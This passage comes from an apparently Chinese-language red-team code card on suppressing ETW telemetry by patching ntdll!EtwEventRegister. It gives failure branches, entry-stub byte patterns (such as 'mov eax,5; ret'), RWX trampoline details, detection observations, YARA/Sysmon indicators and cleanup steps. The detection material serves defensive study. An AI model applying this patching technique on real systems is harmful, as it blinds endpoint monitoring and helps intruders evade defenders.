| provider 在补丁前已注册 | `preHandle` 不经过 `EtwEventRegister`，补丁后 `EventWrite` 仍返回成功且事件照常产出（`trigger.pre_registered_write`）；本卡用该步骤显式演示此失败分支 | 0 | `E_OK`（提示：过滤只对新注册生效，见「调用链关键约定」第 6 条） |
| provider 忽略返回值仍写事件 | `deny` 下注册返回 5，若调用方不检查则带 0 句柄或未初始化句柄继续；程序把句柄预置 0，`EventWrite` 仅为无效果，日志记录原始状态码而不假定固定值；若调用方未清零句柄，属其自身未定义行为 | 0 或 3（`handle_zero=0` 时仅记 WARN/rc=3） | `E_OK` / `E_VERIFY`（`trigger.deny_register`） |
| 误伤系统 provider 致日志缺失 | 程序只注册自备隔离测试 GUID，不注册系统或第三方 provider；若配置把 `<PROVIDER_GUID>` 改成其它已在本进程注册的 provider 且该注册发生在补丁后，过滤模式会注销其句柄，导致该 provider 本进程事件缺失，需重启宿主恢复；`deny` 模式则会让补丁后所有新注册 provider 失败 | 0 | `E_OK`（`trigger.filter_result`/`trigger.deny_register`；配置者自担隔离靶场实验，不用于真实系统） |
| `EtwEventRegister` 导出缺失 | 记 `export.absent` 并提示回退到写入路径补丁卡（R-C2X-195/R-C2X-31），不隐式改写其它导出 | 1 | `E_NOT_FOUND` |
| 入口首字节为 `E9` 或 `FF 25`（疑似已有 hook） | 不写入，记 `hook.reject` | 3 | `E_VERIFY` |
| 入口已是 6 字节拒绝桩、序言含 RIP 相对/相对跳转或未支持指令、入口页非 `MEM_IMAGE`/已提交/可执行、`ntdll` 不在 System32、导出地址越界、恢复后注册仍失败 | 在相应阶段拒绝并回滚已做改动（`PatchGuard`），未改入口时直接退出 | 3 | `E_VERIFY`（`hook.reject`/`fatal`/`patch.rollback`） |
| `VirtualProtect`/`VirtualAlloc` 被拒或入口恢复失败 | 拒绝写入口或记 `patch.rollback_failed`；若入口已被写入而恢复失败，按权限错误退出并由 `main` 记 `fatal`，兜底为结束该自有测试进程 | 4 | `E_PERM` |
| 配置 JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容 | 文件层拒绝，不继续合并 | 3 | `E_JSON` |
| 已知字段非字符串、非法枚举/GUID、`--hold-ms` 越界、未知选项、显式配置不存在 | 配置或命令行校验失败 | 3 或 1 | `E_VERIFY`（类型）/ `E_ARG` |
| 非权限类系统调用失败、标准或未知异常 | `main` 统一兜底，先由 `PatchGuard` 尝试恢复入口 | 2 | `E_INTERNAL` |

## 对应检测观测

以下观测点按库内 [检测映射：ETW 架构与遥测绕过](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.2、2.3、3.2 节与 [机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 整理；本卡只做文档核对，未在实机采集事件，事件号、字段名与返回码以目标 Windows 版本为准，库内规则名与阈值**写卡时回填**。

- **进程内 provider 注册/注销事件异常**：`EventRegister` 与 `EventUnregister` 是进程范围操作，按归档文档第 136–164 行，句柄只在进程内有效。`deny` 模式下本进程目标 provider 的注册调用返回 `ERROR_ACCESS_DENIED`（5），随后没有成功注册记录、没有对应 `EventUnregister`，事件面缺失；`trampoline-filter` 模式下注册调用看似成功，但紧接着出现同一 `RegHandle` 的 `EventUnregister`，且调用方持有的句柄为 0，表现为「注册后立刻注销」的成对行为。可观测点：ETW 会话中的 provider 注册/启用/写入事件（含目标测试 GUID 的事件计数从基线变为 0 或骤降）、provider 启用回调 `EnableCallback` 未触发、进程内 provider 数量变化（Win7 上限 1024、Win8+ 上限 2048，见归档 `EventRegister` 文档第 166–172 行）、`EventWrite` 调用返回码分布（`ERROR_SUCCESS`、`ERROR_ACCESS_DENIED` 或其它，随调用方与构建变化）。规则名与阈值**写卡时回填**。
- **指定 provider 事件在会话中缺失**：在隔离靶场先用外部自建 ETW 会话订阅 `<PROVIDER_GUID>` 对应测试 provider（会话创建与启用由采集侧完成，本程序不创建会话），记录补丁前基线事件条数；`deny` 与 `trampoline-filter` 下补丁后新注册的 provider 事件不出现，而未匹配对照 provider 与手工写入的基线事件仍在；恢复后重新注册可再次看到事件。判读时要排除「无会话监听」「`EventWrite` 本身返回成功但事件被过滤」「`EventsLost`/`RealTimeBuffersLost` 非零」与 `EVENT_WRITE_FLAG_INPRIVATE`/`EventWriteEx` Filter 排除等合法原因（见检测映射第 2.2、4 节），对照会话统计后再归因。规则名与阈值**写卡时回填**。
- **`ntdll` 代码页改写与入口字节特征**：安装与恢复各出现一次 `VirtualProtect`/`NtProtectVirtualMemory` 对 `ntdll` `.text` 页的保护翻转（`PAGE_EXECUTE_READ` 0x20 → `PAGE_EXECUTE_READWRITE` 0x40 → 还原），`VirtualQuery` 高频轮询可能错过短暂 RWX 窗口；ETW-TI `Microsoft-Windows-Threat-Intelligence` 的 `NtProtectVirtualMemory` 事件可带 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect` 与调用栈（需 Anti-Malware PPL/LightProtection 消费权限，字段随构建变化）。入口字节特征：`deny` 为 `B8 05 00 00 00 C3`（`mov eax, 5; ret`），`trampoline-filter` 为 `48 B8 <8 字节地址> FF E0`（`mov rax, imm64; jmp rax`），与磁盘 `System32\ntdll.dll` 导出原字节或已知基线比对可见差异；YARA/内存扫描规则应同时覆盖两种前缀并与「`ntdll` 导出名引用 + 代码页改写」上下文联用（另见检测映射第 3.2 节对 `33 C0 C3`/`B8 01 00 00 00 C3` 等写入路径补丁特征的描述）。规则名与阈值**写卡时回填**。
- **RWX 私有 trampoline 页**：`trampoline-filter` 模式用 `VirtualAlloc` 分配 4 KiB `MEM_PRIVATE`、`PAGE_EXECUTE_READWRITE` 匿名页，内容为被复制的 `ntdll` 入口序言指令与回跳原函数的绝对跳转；页的 PE 归属为空、不属任何模块，按「私有可执行页」或「含 `ntdll` 派生字节的匿名可执行页」枚举可见。误报来自 JIT、解压缓冲与自修改代码；进程退出或 `restorePatch` 后该页被 `VirtualFree` 释放。规则名与阈值**写卡时回填**。
- **Sysmon 与主机关联事件**：本卡只在当前进程内自改 `ntdll` 代码页并注册/注销自有 provider，不跨进程，通常**不产生** Sysmon 8（`CreateRemoteThread`）或 10（`ProcessAccess`）；直接运行靶场 EXE 时可见 Sysmon 1（`ProcessCreate`：`Image`、`CommandLine`、`ParentImage`、`Hashes`）与安全日志 4688（启用命令行审计时）；不加载新模块，Sysmon 7（`ImageLoad`）不直接命中。字段与采集配置见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)；周边规则入口见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。
- **ATT&CK 回填**：`T1562.006`（Impair Defenses: Indicator Blocking，<https://attack.mitre.org/techniques/T1562/006/>，对应清单行指定编号；本卡抑制本进程 provider 注册与事件产出）。库内该卡专属检测规则映射条目与具体规则名**写卡时回填**；收尾按库内检测映射与交接流程同步。

## 清理与回滚

- 程序内正常回滚：`runTriggers` 在完成触发与对照后调用 `restorePatch` 写回入口原字节、`FlushInstructionCache`、按进入前的 `oldProtect` 还原页保护，并用 `VirtualFree(..., MEM_RELEASE)` 释放 trampoline 页；`PatchGuard` 在未正常恢复即发生异常时于析构中再次尝试回滚并记 `patch.rollback`。两种方案都只存在于进程内存，正常或异常退出后入口字节与页保护即随进程消失。
- 异常或回滚失败处理：若 `restorePatch` 返回权限/内部错误，日志记 `patch.rollback_failed` 并以退出码 4（`E_PERM`）或 2（`E_INTERNAL`）退出；由于补丁只在本进程地址空间内，终止该自有靶场测试进程或用干净快照重启即恢复，不手工改写系统 `ntdll.dll`、不对 `System32\ntdll.dll` 做任何文件级替换。
- 重新注册与宿主重启：被 `trampoline-filter` 注销并清零句柄、或被 `deny` 拒绝注册的 provider，在入口恢复后**不会自动恢复**，须由宿主重启后重新调用注册（本程序在恢复后仅用一次新的注册验证入口已复原）；若在隔离靶场中把 `<PROVIDER_GUID>` 指向了该进程内已有/系统组件使用的 provider，结束宿主进程并重新启动以恢复其事件，同时检查系统事件日志与自建 ETW 会话是否恢复产出。
- 复验方法：正式运行后核对 `stderr` 最后一条为 `flow.ok`（异常路径为 `fatal` 及 `patch.rollback`/`patch.rollback_failed`）；用只读工具或新进程比对 `ntdll` 磁盘副本与内存入口字节已回到原状；`VirtualQuery` 检查入口页保护为基线 `PAGE_EXECUTE_READ`（0x20，随构建可能不同）且无残留 RWX 私有页；`--selftest` 可重复执行且不改变任何状态。
- 删除测试产物：删除编译产生的 `EtwEventRegister返回值篡改.exe`、`.obj`、重定向的 `stderr` 日志与临时 `cskf.json`；核对仓库只保留本卡 Markdown，无二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_PATCH_MODE`、`CSKF_PROVIDER_GUID`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_PATCH_MODE CSKF_PROVIDER_GUID`）；若为观测临时启用 ETW 会话或采集器，用备份配置恢复并停掉自建会话、删除采集到的 `.etl`/`.evtx` 副本；复验 `Get-ChildItem Env:CSKF_*` 为空且会话/采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-197 需求行与交付约定）。
- [检测映射：ETW 架构与遥测绕过](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.2、2.3、3.2、4 节、[机制与源码拆解：ETW 架构与绕过](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md)、[上游原文/README.md](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/README.md)：provider 注册/启用、写入路径补丁、观测面与盲区（静态阅读，未实测）。
- 归档官方文档原文：[EventRegister function (evntprov.h)](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventregister.md)（失败清零句柄、进程范围、进程内 provider 上限、多数代码忽略返回值）、[EventUnregister function (evntprov.h)](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventunregister.md)、[EventWrite function (evntprov.h)](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwrite.md)、[EventWriteEx function (evntprov.h)](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwriteex.md)、[Writing Manifest-based Events](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/win32/desktop-src/ETW/writing-manifest-based-events.md)、[Event Metadata Overview](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/win32/desktop-src/ETW/event-metadata-overview.md)。
- 同主题代码卡：[EtwEventWriteString 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWriteString补丁.md)（R-C2X-195，磁盘 `ntdll` 导出比对与写入路径 3 字节桩）、[EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）、[NtTraceEvent 与 EtwEventWriteFull 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32）；本卡不复用其源码，仅沿用相同的配置、日志与失败分支口径。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)：事件字段、规则方向与关联日志入口。

### 官方文档与标准（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| EventRegister function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventregister> | 库内归档文档 `ms.date 12/05/2018` | 文档 CC BY 4.0 |
| EventUnregister function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventunregister> | 库内归档文档 | 文档 CC BY 4.0 |
| EventWrite function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwrite> | 库内归档文档 | 文档 CC BY 4.0 |
| EventWriteEx function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwriteex> | 库内归档文档 | 文档 CC BY 4.0 |
| Writing Manifest-based Events | Microsoft（MicrosoftDocs/win32） | <https://learn.microsoft.com/en-us/windows/win32/etw/writing-manifest-based-events> | 库内归档文档 | 文档 CC BY 4.0 |
| VirtualAlloc function / VirtualProtect function | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> | 页面版本以官方站点为准 | 文档 CC BY 4.0 |
| FlushInstructionCache function | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 页面版本以官方站点为准 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1562.006 Impair Defenses: Indicator Blocking | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562/006/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、GUID、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；`ntdll!EtwEventRegister` 等未公开文档的导出语义来自公开逆向共识与系统导出表，未在目标构建上反汇编核对。文中不含真实 C2 地址、令牌、凭据、密钥与真实恶意代码；示例中的 GUID、时间戳、RVA、入口字节与返回码均为虚构或运行时派生，测试 provider 仅用于本机隔离靶场。
取得日期：2026-12-23。
